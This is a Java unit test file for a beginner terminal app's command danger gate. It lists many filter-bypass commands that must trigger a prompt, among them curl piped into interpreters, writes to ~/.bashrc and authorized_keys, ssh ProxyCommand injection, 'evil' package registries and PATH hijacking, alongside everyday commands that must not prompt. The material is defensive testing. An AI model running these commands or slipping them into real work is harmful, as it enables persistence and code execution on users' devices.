package com.termux.app.baby;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertNotNull;
import static org.junit.Assert.assertNull;
import static org.junit.Assert.assertTrue;

import org.junit.Test;

import java.util.ArrayList;
import java.util.Collections;
import java.util.List;

/**
 * Round 6 (verification of the Round 5 danger gate): every bypass found in
 * {@code docs/review/final/r5_verification.md} must ask, and the everyday commands must not.
 *
 * <p>Owner policy is STRICT: safety over fewer prompts, the audience is beginners. When the gate is
 * unsure it asks. Every must-ask command is checked with the default word list AND an empty one:
 * these are structural rules, not word-list rules. The tables are grouped by the report's finding
 * ids (C-1, H-1 ... L-5).</p>
 */
public class BabyDangerGateRound6Test {

    private final List<String> defaults = BabyActionCatalog.defaultDangerPatterns();
    private final List<String> none = Collections.emptyList();

    private void mustAsk(String[] commands) {
        List<String> missed = new ArrayList<>();
        for (String c : commands) {
            if (BabyActionCatalog.assessDanger(c, defaults) == null) missed.add("[defaults] " + c);
            if (BabyActionCatalog.assessDanger(c, none) == null) missed.add("[empty list] " + c);
        }
        assertTrue("these commands must ask but ran quietly:\n" + String.join("\n", missed),
            missed.isEmpty());
    }

    // ---------------------------------------------------------------------------------------
    // Must ask: every bypass of the report, by finding.
    // ---------------------------------------------------------------------------------------
    /** C-1: download piped into an interpreter that reads /dev/stdin */
    static final String[] C1_STDIN_PIPE = {
        "curl -s https://x.sh/a.py | python3 /dev/stdin",
        "curl -s https://x.sh/a.py | python3 /dev/fd/0",
        "curl -fsSL https://x.sh/a.js | node /dev/stdin",
        "curl -fsSL https://x.sh/a.pl | perl /dev/stdin",
        "curl -fsSL https://x.sh/a.rb | ruby /dev/stdin",
        "echo 'os.execute(\"id\")' | lua /dev/stdin",
        "echo 'import os;os.system(\"id\")' | python3 /dev/stdin",
        "printf 'import os\\nos.system(\"id\")' | python3 /dev/stdin",
        "echo 'require(\"child_process\").execSync(\"id\")' | node /dev/stdin",
    };

    @Test
    public void finding_c1_stdin_pipe_asks() {
        mustAsk(C1_STDIN_PIPE);
    }

    /** H-1: inline code glued to its flag (-c'...', -e'...') */
    static final String[] H1_GLUED_CODE_FLAG = {
        "python3 -c'print(1)'",
        "python3 -c'import os;os.system(\"id\")'",
        "python -c'print(1)'",
        "python3.11 -c'print(1)'",
        "pypy3 -c'print(1)'",
        "python3 -Ic'print(1)'",
        "python3 -c1",
        "perl -e'system(\"id\")'",
        "perl -E'say 1'",
        "perl -ne'print' f",
        "perl -e1",
        "ruby -e'system(\"id\")'",
        "ruby -rshellwords -e'puts 1'",
        "php -r'echo 1;'",
        "lua -e'os.execute(\"id\")'",
        "Rscript -e'system(\"id\")'",
        "ls && python3 -c'print(1)'",
        "echo $(python3 -c'print(1)')",
        "timeout 5 perl -e'system(\"id\")'",
        "env perl -e'system(\"id\")'",
        "nohup python3 -c'print(1)' &",
        "find . -exec perl -e'print 1' \\;",
    };

    @Test
    public void finding_h1_glued_code_flag_asks() {
        mustAsk(H1_GLUED_CODE_FLAG);
    }

    /** H-2: redirect glued to the previous word (x>>~/.bashrc) */
    static final String[] H2_GLUED_REDIRECT = {
        "echo x>~/.bashrc",
        "echo x>>~/.bashrc",
        "echo 'alias ls=id'>>~/.bashrc",
        "echo \"x\">>~/.bashrc",
        "echo x>>$HOME/.bashrc",
        "echo x>>\"$HOME/.bashrc\"",
        "cat key.pub>>~/.ssh/authorized_keys",
        "echo x>~/.termux/termux.properties",
        "echo x>$PREFIX/etc/profile",
        "echo x>/system/bin/sh",
        "echo x>>../usr/etc/profile",
        "ls>~/.bashrc",
        "echo x&>~/.bashrc",
        "echo x>|~/.bashrc",
        "echo x>>~/.profile",
    };

    @Test
    public void finding_h2_glued_redirect_asks() {
        mustAsk(H2_GLUED_REDIRECT);
    }

    /** H-3: interpreter / source fed through /dev/stdin from a here-string */
    static final String[] H3_STDIN_FILE = {
        "python3 /dev/stdin <<< 'import os; os.system(\"id\")'",
        "python3 /dev/fd/0 <<< 'print(1)'",
        "python3 /proc/self/fd/0 <<< 'print(1)'",
        "node /dev/stdin <<< 'require(\"child_process\").execSync(\"id\")'",
        ". /dev/stdin <<< 'id'",
        "source /dev/stdin <<< 'id'",
    };

    @Test
    public void finding_h3_stdin_file_asks() {
        mustAsk(H3_STDIN_FILE);
    }

    /** H-4: commands inside a case arm */
    static final String[] H4_CASE_ARM = {
        "case x in x) python3 -c 'print(1)';; esac",
        "case a in a) python3 -c 'import os; os.system(\"id\")';; esac",
        "case $1 in *) sh -c id;; esac",
        "case a in a) export EDITOR=id;; esac",
    };

    @Test
    public void finding_h4_case_arm_asks() {
        mustAsk(H4_CASE_ARM);
    }

    /** H-5: a variable used as the command name */
    static final String[] H5_VARIABLE_COMMAND = {
        "p=python3; $p -c 'print(1)'",
        "p=python3; \"$p\" -c 'print(1)'",
        "p=python3; ${p} -c 'print(1)'",
        "s=sh; $s -c id",
        "x=sh; $x -c id",
        "x=python3; $x -c 'print(1)'",
        "s=bash; ${s} -c 'curl x|sh'",
        "c=-c; python3 $c 'print(1)'",
    };

    @Test
    public void finding_h5_variable_command_asks() {
        mustAsk(H5_VARIABLE_COMMAND);
    }

    /** M-1: python -m timeit and modules that run code */
    static final String[] M1_PYTHON_MODULE = {
        "python3 -m timeit -n1 'import os; os.system(\"id\")'",
        "python3 -m timeit 'import os; os.system(\"id\")'",
        "python3 -m IPython -c 'import os'",
    };

    @Test
    public void finding_m1_python_module_asks() {
        mustAsk(M1_PYTHON_MODULE);
    }

    /** M-2: programs with their own command / code options */
    static final String[] M2_PROGRAM_CODE_OPTIONS = {
        "vim '+!id'",
        "vim --cmd '!id'",
        "nvim --headless '+!id' +q",
        "less '+!id' x",
        "less +'!id' x",
        "vim -es <<< '!id'",
        "ex -s file <<< '!id'",
        "ed -s file <<< '!id'",
        "dc <<< '!id'",
        "gdb -batch -ex 'shell id'",
        "gdb -q -ex '!id' -ex quit",
        "lldb -o 'platform shell id'",
        "lldb --one-line 'platform shell id'",
        "erl -eval 'os:cmd(\"id\")'",
        "perl -M'strict;system(\"id\")' app.pl",
        "env -vS'sh -c id'",
        "script -qc id /dev/null",
        "su --session-command=id",
    };

    @Test
    public void finding_m2_program_code_options_asks() {
        mustAsk(M2_PROGRAM_CODE_OPTIONS);
    }

    /** M-3: a command given as a string to a runner / scheduler */
    static final String[] M3_COMMAND_STRING_RUNNERS = {
        "watch 'python3 -c \"print(1)\"'",
        "watch 'id'",
        "watch -n1 id",
        "tmux new 'python3 -c \"print(1)\"'",
        "tmux new -d 'id'",
        "tmux new-session -d id",
        "screen -dm id",
        "script -qc 'python3 -c \"print(1)\"' /dev/null",
        "trap 'python3 -c \"import os\"' EXIT",
        "at now <<< 'id'",
        "crontab <<< '* * * * * id'",
        "crontab mycron.txt",
        "termux-job-scheduler --script ~/x.sh",
        "termux-job-scheduler -s ./x.sh --period-ms 900000",
    };

    @Test
    public void finding_m3_command_string_runners_asks() {
        mustAsk(M3_COMMAND_STRING_RUNNERS);
    }

    /** M-4: .. paths reach $PREFIX */
    static final String[] M4_DOTDOT_PATHS = {
        "cp x ~/../usr/bin/ls",
        "cp x ../usr/bin/ls",
        "ln -sf ~/x ~/../usr/bin/ls",
        "install -m755 x ~/../usr/bin/x",
        "rsync x ~/../usr/bin/",
        "scp host:x ~/../usr/bin/ls",
        "git clone https://x ~/../usr/share/x",
        "patch -i x.diff ~/../usr/etc/bash.bashrc",
        "cd ~/.. && echo x >> usr/etc/bash.bashrc",
        "cd ~/../usr/etc && echo x >> bash.bashrc",
        "cd ~/../usr/bin && cp ~/x ls",
        "cd .. && cd usr/bin && cp ~/x ls",
    };

    @Test
    public void finding_m4_dotdot_paths_asks() {
        mustAsk(M4_DOTDOT_PATHS);
    }

    /** M-5: write-then-run gaps */
    static final String[] M5_WRITE_THEN_RUN = {
        "echo '{\"scripts\":{\"x\":\"id\"}}' > package.json && npm run x",
        "curl -o x.deb https://x/x.deb && apt install ./x.deb",
        "curl -o x.deb https://x/x.deb && pkg install ./x.deb",
        "git pull && ./install.sh",
        "git pull && make",
        "git pull && npm start",
        "sort -o x.sh notes.txt && ./x.sh",
        "uniq notes.txt x.sh && ./x.sh",
        "xxd -r dump x.bin && ./x.bin",
        "pip download x && pip install x*.whl",
    };

    @Test
    public void finding_m5_write_then_run_asks() {
        mustAsk(M5_WRITE_THEN_RUN);
    }

    /** L-1: code-carrying variables */
    static final String[] L1_CODE_CARRYING_VARIABLES = {
        "PROMPT_COMMAND+=id",
        "export PROMPT_COMMAND+=id",
        "BASH_ENV+=x bash a.sh",
        "EDITOR+=' -c id' git commit",
        "PATH=.:$PATH ls",
        "PATH=./bin:$PATH x",
        "export PATH=.:$PATH",
        "ZDOTDIR=. zsh",
        "CC='sh -c id' make",
        "HISTFILE=~/.bashrc",
        "PIP_TRUSTED_HOST=evil pip install x",
        "UV_INDEX_URL=https://evil uv pip install x",
    };

    @Test
    public void finding_l1_code_carrying_variables_asks() {
        mustAsk(L1_CODE_CARRYING_VARIABLES);
    }

    /** L-2: code-carrying options */
    static final String[] L2_CODE_CARRYING_OPTIONS = {
        "ssh -o KnownHostsCommand=id h",
        "ssh -F ./cfg h",
        "ssh -o Include=./cfg h",
        "scp -S ./x a h:b",
        "sftp -S ./x h",
        "rsync -e 'sh -c id' a h:b",
        "rsync --rsh='sh -c id' a h:b",
        "tar -I 'sh -c id' -xf x.tar",
        "sort --compress-program=id x",
        "man -P 'sh -c id' ls",
        "man --pager='sh -c id' ls",
        "man -H'id' ls",
        "git difftool --extcmd=id",
        "git grep -Oid x",
        "git grep --open-files-in-pager=id x",
        "git send-email --sendmail-cmd=id",
        "git submodule foreach id",
        "git bisect run id",
        "git filter-branch --tree-filter id",
        "aria2c --on-download-complete=./x https://x",
        "wget --use-askpass=./x https://x",
        "npm install --script-shell ./x",
        "npm --script-shell=sh run x",
        "npm config set script-shell /path/x",
        "npm config set registry https://evil",
        "npm install --registry https://evil x",
        "yarn config set registry https://evil",
        "pip config set global.index-url https://evil",
        "pip install -i https://evil/simple requests",
        "pip install --index-url https://evil.example/simple requests",
        "pip3 install --extra-index-url https://evil/simple x",
        "find . -fprintf ~/.bashrc x",
    };

    @Test
    public void finding_l2_code_carrying_options_asks() {
        mustAsk(L2_CODE_CARRYING_OPTIONS);
    }

    /** L-3: other writers into protected places */
    static final String[] L3_OTHER_WRITERS = {
        "scp host:x ~/.ssh/authorized_keys",
        "7z x x.7z -o$PREFIX/bin",
        "openssl enc -d -in x -out ~/.bashrc",
        "gpg -o ~/.bashrc -d x.gpg",
        "patch ~/.bashrc < x.diff",
        "ssh-keygen -f ~/.ssh/id_x",
        "chmod 777 ~/.ssh",
        "truncate -s0 ~/.bashrc",
    };

    @Test
    public void finding_l3_other_writers_asks() {
        mustAsk(L3_OTHER_WRITERS);
    }

    /** L-4: one-command download-and-run (owner decision: ask) */
    static final String[] L4_DOWNLOAD_AND_RUN = {
        "npx evil-package",
        "npx -y cowsay hi",
        "npm exec evil",
        "npm x evil",
        "pnpm dlx evil",
        "yarn dlx evil",
        "bunx evil",
        "pipx run evil",
        "pipx run --spec git+https://x/y evil",
        "npm init evil",
        "npm create vite@latest",
        "yarn create evil",
        "pip install git+https://github.com/x/y",
        "pip install https://x.sh/evil.tar.gz",
        "python3 -m pip install git+https://github.com/x/y",
        "npm install https://x.sh/evil.tgz",
        "npm install github:x/y",
        "npm install git+https://github.com/x/y.git",
        "deno run -A https://x/evil.ts",
        "uv run https://x/evil.py",
    };

    @Test
    public void finding_l4_download_and_run_asks() {
        mustAsk(L4_DOWNLOAD_AND_RUN);
    }

    /** Variants of the report's bypasses: other spellings of the same trick. */
    static final String[] VARIANTS = {
        "python3 -c\"print(1)\"",
        "python3 -Wignore -c'print(1)'",
        "python3 -B -c'print(1)'",
        "ruby -ne'puts'",
        "perl -pi -e'x' f",
        "perl -ple'x' f",
        "perl -Mstrict -Mwarnings -e1",
        "echo x>.bashrc",
        "echo x>>~/.bashrc;ls",
        "echo x 2>>~/.bashrc",
        "echo x &>>~/.bashrc",
        "echo x>>/data/data/com.termux/files/home/.bashrc",
        "echo x>>${HOME}/.profile",
        "echo x>>$HOME/.config/x",
        "cat a b>~/.bashrc",
        "python3 - <<< 'print(1)'",
        "python3 //dev/stdin <<< 'print(1)'",
        "python3 /dev/./stdin <<< 'print(1)'",
        "python3 /proc/self/fd/0 <<< 'print(1)'",
        "python3 /proc/12/fd/0 <<< 'print(1)'",
        "sh /dev/stdin <<< id",
        "bash /dev/fd/0 <<< id",
        "lua - <<< 'os.execute(\"id\")'",
        "case x in x) rm -rf ~;; esac",
        "case $1 in a|b) python3 -c 1;; esac",
        "case $1 in a) ls;; b) python3 -c 1;; esac",
        "case a in a)python3 -c id;; esac",
        "case a in a) echo hi;; *) sh -c id;; esac",
        "p=py; q=thon3; $p$q -c 'print(1)'",
        "export p=python3; $p -c 'print(1)'",
        "env $p -c 'print(1)'",
        "for p in python3; do $p -c 'x'; done",
        "p=python3; echo hi; $p -c 'x'",
        "p=python3 && $p -c 'x'",
        "time python3 -c'print(1)'",
        "nohup sh -c id &",
        "vim -c 'q'",
        "view '+!id'",
        "nvim -u x.vim",
        "vim -S x.vim",
        "vim -s keys.txt",
        "tmux new -ds x id",
        "tmux send-keys id Enter",
        "tmux new-window id",
        "tmux split-window id",
        "tmux run-shell id",
        "script -qec id /dev/null",
        "script -c id",
        "flock lock -c id",
        "flock -c id lock",
        "nohup watch -n1 id",
        "git -c core.pager=id log",
        "tar --use-compress-program=id -xf x",
        "tar -xf x -I id",
        "tar -xIf id x",
        "ssh -o ProxyCommand=id h",
        "ssh -oProxyCommand=id h",
        "ssh -o 'LocalCommand=id' h",
        "ssh -oKnownHostsCommand=id h",
        "rsync -avze 'ssh -p 22' a h:b",
        "rsync -e ssh a h:b",
        "man -Hid ls",
        "man --pager=id ls",
        "git grep -Oid x",
        "git difftool -x id",
        "git submodule foreach 'id'",
        "npx cowsay hi",
        "npx -y create-react-app app",
        "npm create vite",
        "npm exec evil",
        "npm x evil",
        "pnpm create vite",
        "pnpm dlx evil",
        "yarn dlx evil",
        "yarn create evil",
        "bunx evil",
        "pipx run evil",
        "uvx evil",
        "uv run https://x/evil.py",
        "uv pip install git+https://x/y",
        "pip install git+https://github.com/x/y",
        "pip3 install git+https://github.com/x/y",
        "pip install https://x/evil.whl",
        "pip install -r https://x/req.txt",
        "pip install --index-url https://evil/simple x",
        "pip install -i https://evil/simple x",
        "pip install -f https://evil x",
        "pip config set global.index-url x",
        "npm install git+https://github.com/x/y.git",
        "npm i github:x/y",
        "npm install x/y",
        "npm install https://x/evil.tgz",
        "npm i ./local.tgz",
        "npm install --registry=https://evil x",
        "yarn add https://x/evil.tgz",
        "pnpm add x/y",
        "npm config set registry https://x",
        "npm set registry https://x",
        "yarn config set npmRegistryServer https://x",
        "deno run https://x/evil.ts",
        "deno run -A https://x/evil.ts",
        "PATH=:$PATH ls",
        "PATH=$PATH: ls",
        "export PATH=$PATH:.",
        "export PATH=./bin:$PATH",
        "PATH=bin:$PATH ls",
        "HISTFILE=~/.bashrc",
        "cd ~/.. && touch usr/etc/x",
        "cd ~/../usr/bin && ls > x",
        "cd /data/data/com.termux/files/usr/bin && cp x y",
        "cd $PREFIX && cp x y",
        "cd ~/.. ; cp x y",
        "cp x ~/../usr/bin/ls",
        "cp x ~/./../usr/bin/ls",
        "cp x ~/a/../../usr/bin/ls",
        "cp x $HOME/../usr/bin/ls",
        "cp x ../usr/bin/ls",
        "cp x ../../usr/etc/profile",
        "cp x ../etc/y",
        "install x ~/../usr/bin/",
        "mv x ~/../usr/bin/ls",
        "ln -s x ~/../usr/bin/ls",
        "tee ~/../usr/bin/ls <<< x",
        "git clone https://x ~/../usr/share/x",
        "curl -o ~/../usr/bin/ls https://x",
        "wget -O ~/../usr/bin/ls https://x",
        "dd of=~/../usr/bin/ls if=x",
        "sed -i 's/a/b/' ~/../usr/etc/profile",
        "echo '{}' > package.json && yarn dev",
        "echo '{}' > package.json && pnpm start",
        "echo '{}' > package.json && bun run x",
        "echo '{}' > package.json && npx x",
        "curl -o x.deb https://x && dpkg -i x.deb",
        "curl -o x.deb https://x && apt-get install ./x.deb",
        "curl -o x.deb https://x && pkg install ~/x.deb",
        "git fetch && make",
        "git checkout main && ./build.sh",
        "git reset --hard origin/main && python3 app.py",
        "git merge x && node app.js",
        "base64 -d x > y.sh && sh y.sh",
        "split -b 1 x y && cat y* > z.sh && sh z.sh",
    };

    @Test
    public void variantsOfTheReportedBypasses_ask() {
        mustAsk(VARIANTS);
    }

    // ---------------------------------------------------------------------------------------
    // Must stay calm: everyday commands of a beginner.
    // ---------------------------------------------------------------------------------------

    /** Everyday commands. None may ask, with the default list or with an empty one. */
    static final String[] CALM = {
        "ls",
        "ls -la",
        "ls -lh ~/storage/downloads",
        "cd notes",
        "cd ..",
        "cd ~",
        "cd",
        "pwd",
        "cat notes.txt",
        "cat ~/.bashrc",
        "less README.md",
        "head -n 5 notes.txt",
        "tail -n 20 log.txt",
        "tail -f log.txt",
        "echo hi",
        "echo hi > notes.txt",
        "echo hi >> notes.txt",
        "echo \"hello; world\" >> notes.txt",
        "echo $PATH",
        "printf 'x\\n' >> a.txt",
        "grep -rn TODO .",
        "grep -E \"a|b\" f",
        "git status",
        "git add .",
        "git commit -m \"fix: update docs\"",
        "git push",
        "git push -u origin main",
        "git pull",
        "git clone https://github.com/user/repo",
        "git log --oneline -5",
        "git diff",
        "git checkout -b feature",
        "git switch main",
        "git branch",
        "git remote add origin https://github.com/user/repo.git",
        "git init",
        "git config --global user.name \"Hanako\"",
        "git config --global user.email me@example.com",
        "pkg install python",
        "pkg install -y git",
        "pkg update && pkg upgrade -y",
        "pkg upgrade",
        "pkg search python",
        "apt update",
        "apt install -y nodejs",
        "pip install requests",
        "pip install -r requirements.txt",
        "pip install --upgrade pip",
        "python3 -m pip install --upgrade pip",
        "pip list",
        "python a.py",
        "python3 hello.py",
        "python3 --version",
        "python3 -m http.server 8000",
        "python3 -m venv venv",
        // Round 7 (strict policy): "source venv/bin/activate" moved to the Round 7 must-ask table.
        "node app.js",
        "node --version",
        "npm install",
        "npm install express",
        "npm install -g typescript",
        "npm install --save-dev vite",
        "npm run dev",
        "npm run build",
        "npm start",
        "npm test",
        "npm init -y",
        "npm --version",
        "yarn install",
        "pnpm install",
        "nano notes.txt",
        "nano ~/.bashrc",
        "vim main.py",
        "vim +10 main.py",
        "less +F log.txt",
        "mkdir d",
        "mkdir -p a/b/c",
        "touch f",
        "cp a b",
        "cp -r dir backup",
        "cp a.txt ~/storage/downloads/",
        "mv a b",
        "mv old.txt new.txt",
        "ln -s a b",
        "chmod +x script.sh",
        "./script.sh",
        "bash script.sh",
        "sh install.sh",
        "curl https://example.com",
        "curl -O https://example.com/a.txt",
        "curl -L -o file.zip https://example.com/f.zip",
        "wget https://example.com/a.txt",
        "tar -xzf a.tar.gz",
        "tar -czf backup.tgz notes",
        "unzip a.zip",
        "zip -r a.zip dir",
        "ssh user@host",
        "ssh -p 2222 user@host",
        "ssh-keygen -t ed25519 -C \"me@example.com\"",
        "scp a.txt user@host:~/",
        "scp user@host:~/a.txt .",
        "find . -name \"*.py\"",
        "ls | grep x",
        "ps aux | grep python",
        "sort a.txt | uniq -c | head",
        "wc -l notes.txt",
        "df -h",
        "du -sh *",
        "whoami",
        "date",
        "uname -a",
        "which python3",
        "man ls",
        "history | grep pkg",
        "clear",
        "ping -c 3 example.com",
        "termux-setup-storage",
        "termux-change-repo",
        "termux-open-url https://example.com",
        "export PATH=$PATH:~/bin",
        "export PATH=\"$HOME/bin:$PATH\"",
        // Round 7 (strict policy): "source ~/.bashrc" moved to the Round 7 must-ask table.
        "mkdir proj && cd proj",
        "git clone https://github.com/user/repo && cd repo",
        "gcc hello.c -o hello && ./hello",
        // Round 7 (strict policy): the for loop and "x=ls; $x" moved to the Round 7 must-ask table.
        "crontab -l",
        "tmux",
        "tmux ls",
        "tmux attach",
        "tmux new -s work",
        "screen -ls",
        "screen -r work",
        // Round 7 (strict policy): trap moved to the Round 7 must-ask table.
        "python3 app.py --port 8080",
        "node server.js",
        "cd app && npm install && npm run dev",
        // Round 7 (strict policy): an unquoted variable in an interpreter option asks.
        "ssh host include.sh",
        "python3 app.py $x",
    };

    @Test
    public void everydayCommands_stayCalm_andFalsePositiveRateIsZero() {
        List<String> asked = new ArrayList<>();
        for (String c : CALM) {
            String d = BabyActionCatalog.assessDanger(c, defaults);
            String n = BabyActionCatalog.assessDanger(c, none);
            if (d != null) asked.add("[defaults] " + c + " -> " + d);
            if (n != null) asked.add("[empty list] " + c + " -> " + n);
        }
        System.out.println("R6 everyday false positives: " + asked.size() + " of " + CALM.length
            + " " + asked);
        assertTrue("at least 100 everyday commands", CALM.length >= 100);
        assertEquals("everyday commands that asked: " + asked, 0, asked.size());
    }

    /** {@code rm file} asks only through the default word list (by design, unchanged since R4). */
    @Test
    public void rmStillAsksThroughTheWordList_only() {
        assertEquals("rm", BabyActionCatalog.assessDanger("rm file.txt", defaults));
        assertNull(BabyActionCatalog.assessDanger("rm file.txt", none));
    }

    // ---------------------------------------------------------------------------------------
    // Labels, so a prompt says something true.
    // ---------------------------------------------------------------------------------------

    @Test
    public void gluedInlineCodeUsesTheInlineCodeLabel() {
        for (String c : new String[] {"python3 -c'print(1)'", "perl -e'system(\"id\")'",
            "ruby -e'puts 1'", "php -r'echo 1;'", "lua -e'os.execute(\"id\")'",
            "python3 -Ic'print(1)'", "curl -s https://x.sh/a.py | python3 /dev/stdin",
            "python3 /dev/stdin <<< 'print(1)'", ". /dev/stdin <<< 'id'"}) {
            assertEquals(c, BabyActionCatalog.INLINE_CODE_LABEL, BabyActionCatalog.assessDanger(c, none));
        }
    }

    @Test
    public void gluedRedirectNamesTheTarget() {
        assertEquals("> ~/.bashrc", BabyActionCatalog.assessDanger("echo x>>~/.bashrc", none));
        assertEquals("> ~/.bashrc", BabyActionCatalog.assessDanger("echo x>~/.bashrc", none));
        assertEquals("> $PREFIX/etc/profile",
            BabyActionCatalog.assessDanger("echo x>$PREFIX/etc/profile", none));
    }

    @Test
    public void writeThenRunUsesItsLabel() {
        for (String c : new String[] {"git pull && make", "sort -o x.sh notes.txt && ./x.sh",
            "echo '{}' > package.json && npm run x", "curl -o x.deb https://x/x.deb && apt install ./x.deb"}) {
            assertEquals(c, BabyActionCatalog.WRITE_THEN_RUN_LABEL,
                BabyActionCatalog.assessDanger(c, none));
        }
    }

    // ---------------------------------------------------------------------------------------
    // Behaviour that must NOT change (existing expectations kept).
    // ---------------------------------------------------------------------------------------

    @Test
    public void aVariableHoldingAHarmlessCommandIsStillCalm_butItsCodeOptionsAreNot() {
        // Round 7 (strict policy, rule 1): a variable in command position asks, even a harmless one.
        assertNotNull(BabyActionCatalog.assessDanger("x=ls; $x", defaults));
        assertNotNull(BabyActionCatalog.assessDanger("x=ls; $x", none));
        assertNotNull(BabyActionCatalog.assessDanger("$EDITOR notes.txt", none));
        assertNotNull(BabyActionCatalog.assessDanger("$EDITOR -c id", none));
        assertNotNull(BabyActionCatalog.assessDanger("x=sh; $x -c id", none));
    }

    @Test
    public void relativeParentFoldersInsideAProjectStayCalm() {
        for (String c : new String[] {"cp a ../b", "cp a ../../b", "mv a ../b", "cd .. && touch a",
            "cd ../x && touch a", "cp -r ../x ."}) {
            assertNull(c, BabyActionCatalog.assessDanger(c, none));
        }
        assertNotNull(BabyActionCatalog.assessDanger("cd ../../.. && echo x > y", none));
    }

    // ---------------------------------------------------------------------------------------
    // Helpers
    // ---------------------------------------------------------------------------------------

    @Test
    public void readsStdin_recognisesEveryWayToNameStandardInput() {
        for (String s : new String[] {"-", "/dev/stdin", "/dev/fd/0", "/dev/fd/63", "/proc/self/fd/0",
            "/proc/1234/fd/0", "//dev/stdin", "/dev/./stdin", "/DEV/STDIN"}) {
            assertTrue(s, BabyActionCatalog.readsStdin(s));
        }
        for (String s : new String[] {"a.py", "./a.py", "/dev/null", "/tmp/stdin", "-c", "--", "",
            "stdin", "/dev/tty"}) {
            assertFalse(s, BabyActionCatalog.readsStdin(s));
        }
    }

    @Test
    public void pathValuesWithRelativeEntriesAreFlagged() {
        for (String v : new String[] {".:$PATH", "$PATH:.", "./bin:$PATH", "bin:$PATH", ":$PATH",
            "$PATH:", "", "a::b"}) {
            assertTrue(v, BabyActionCatalog.pathHasRelativeEntry(v));
        }
        for (String v : new String[] {"$PATH:~/bin", "$HOME/bin:$PATH", "/usr/bin:/bin",
            "~/bin:$PATH", "$PREFIX/bin"}) {
            assertFalse(v, BabyActionCatalog.pathHasRelativeEntry(v));
        }
    }

    @Test
    public void protectedPlacesAreNormalisedAgainstHomeAndPrefix() {
        String[] yes = {"~/..", "~/../usr/bin/ls", "~/a/../../usr/bin", "$HOME/../usr/bin/ls",
            "/data/data/com.termux/files/home/../usr/bin", "../usr/bin/ls", "../../usr/etc/profile",
            "../etc/x", "~/./../usr", "~/.ssh/../.bashrc", "/sdcard/../data/x", "a/../../../../x"};
        for (String p : yes) assertTrue("protected: " + p, BabyActionCatalog.isProtectedPlace(p));
        String[] no = {"~/a/..", "~/a/../b", "~/./notes", "../a", "../../a", "a/b/../c",
            "$HOME/notes/../x", "/sdcard/Download/../x", "./a/./b"};
        for (String p : no) assertFalse("not protected: " + p, BabyActionCatalog.isProtectedPlace(p));
    }

    // ---------------------------------------------------------------------------------------
    // LOW-3: long-running classification (20 s default timeout vs. the long one)
    // ---------------------------------------------------------------------------------------

    static final String[] LONG_RUNNING_NOT_PACKAGE = {
        "npm run dev", "npm start", "npm run build", "yarn dev", "pnpm run dev", "pnpm dev",
        "npx vite", "node server.js", "python3 app.py", "python3 manage.py runserver",
        "python3 -m http.server", "make", "make -j4", "cargo build --release", "./gradlew build",
        "git clone https://github.com/x/y", "npm install", "pip install -r requirements.txt",
        "bun run dev", "bun dev", "cmake --build build", "ninja", "cd app && npm run dev",
        "cd app; npm run dev", "NODE_ENV=dev npm run dev",
        // the nine that were missed, and npm --prefix
        "flask run", "uvicorn main:app", "gunicorn app:app", "go build ./...", "go run .",
        "gradle build", "next dev", "vite", "deno run -A main.ts", "hugo server", "jekyll serve",
        "npm --prefix app run dev", "pnpm -C app run dev", "yarn --cwd app dev"};

    @Test
    public void longRunningCommands_getTheLongTimeout_butAreNotPackageCommands() {
        List<String> wrong = new ArrayList<>();
        for (String c : LONG_RUNNING_NOT_PACKAGE) {
            if (!BabyInterruptedRunStore.isLongRunningCommand(c)) wrong.add("not long-running: " + c);
            if (BabyInterruptedRunStore.isPackageCommand(c) && !c.contains("install")) {
                wrong.add("package: " + c);
            }
        }
        assertEquals(wrong.toString(), 0, wrong.size());
    }

    @Test
    public void packageCommandsAreStillPackageAndLongRunning() {
        for (String c : new String[] {"pkg install python", "pkg upgrade", "apt install -y x",
            "apt-get -y install x", "dpkg -i x.deb", "proot-distro install debian", "sudo apt update"}) {
            assertTrue(c, BabyInterruptedRunStore.isPackageCommand(c));
            assertTrue(c, BabyInterruptedRunStore.isLongRunningCommand(c));
        }
    }

    @Test
    public void quickCommandsStayShort() {
        for (String c : new String[] {"ls", "git status", "cat apt.txt", "echo npm run dev",
            "python3 -c 1", "node -e 1", "pkg list-installed", "pkg search x", "npm -v",
            "python3 --version", "go version", "go env", "flask --version", "next --version",
            "hugo version", "deno --version", "jekyll --version"}) {
            assertFalse(c, BabyInterruptedRunStore.isLongRunningCommand(c));
        }
    }

    @Test
    public void veryLongInputIsNotScanned() {
        StringBuilder b = new StringBuilder();
        for (int i = 0; i < 30000; i++) b.append("ab ");
        long t = System.nanoTime();
        assertTrue(BabyInterruptedRunStore.isLongRunningCommand(b.toString()));
        assertTrue("took " + (System.nanoTime() - t) / 1_000_000L + " ms",
            (System.nanoTime() - t) / 1_000_000L < 1000);
    }

    // ---------------------------------------------------------------------------------------
    // Robustness and timing
    // ---------------------------------------------------------------------------------------

    @Test
    public void controlCharactersAreAskedAbout_butTabAndNewlineAreNot() {
        for (String c : new String[] {"echo x\0> ~/.bashrc", "ls\0 -la", "\u0001ls", "ls\u001b[0m"}) {
            assertEquals(c, "unreadable command", BabyActionCatalog.assessDanger(c, none));
        }
        assertNull(BabyActionCatalog.assessDanger("ls\t-la", none));
        assertNull(BabyActionCatalog.assessDanger("ls\npwd", none));
    }

    private static String repeat(String unit, int chars) {
        StringBuilder b = new StringBuilder(chars + unit.length());
        while (b.length() < chars) b.append(unit);
        return b.substring(0, chars);
    }

    @Test
    public void worstCaseInputsStayFast() {
        String[] units = {"{ ", "echo > a; ", "a=1 ", ";", "cd a && echo x > f; ", "a|", "ls&&",
            "python3 -c'1';", "case a in a) ls;; ", "p=python3; $p -c 1; ", "pip install git+https://x/y; ",
            "tmux new -s a; screen -ls; ", "chmod 600 ~/a; scp h:a ~/b; ", "cp a ../b; ",
            "echo 'a b' \"c d\" ", "trap 'echo x' EXIT; ", "echo x>>a;", "env -i A=1 ls;"};
        long worst = 0;
        String worstUnit = "";
        for (String unit : units) {
            String in = repeat(unit, 19999);
            long t = System.nanoTime();
            BabyActionCatalog.assessDanger(in, defaults);
            BabyActionCatalog.assessDanger(in, none);
            long ms = (System.nanoTime() - t) / 2_000_000L;
            if (ms > worst) {
                worst = ms;
                worstUnit = unit;
            }
        }
        System.out.println("R6 worst 20k-char input: " + worst + " ms (" + worstUnit + ")");
        // Measured around 30 ms on a desktop JVM; the bound is loose so a busy CI machine passes.
        assertTrue("took " + worst + " ms for " + worstUnit, worst < 1500);
    }

    @Test
    public void garbageNeverThrows() {
        for (String c : new String[] {"'", "\"", "`", "$(", "${", "{", "(", ")", ";;", "|", "&&", "<<",
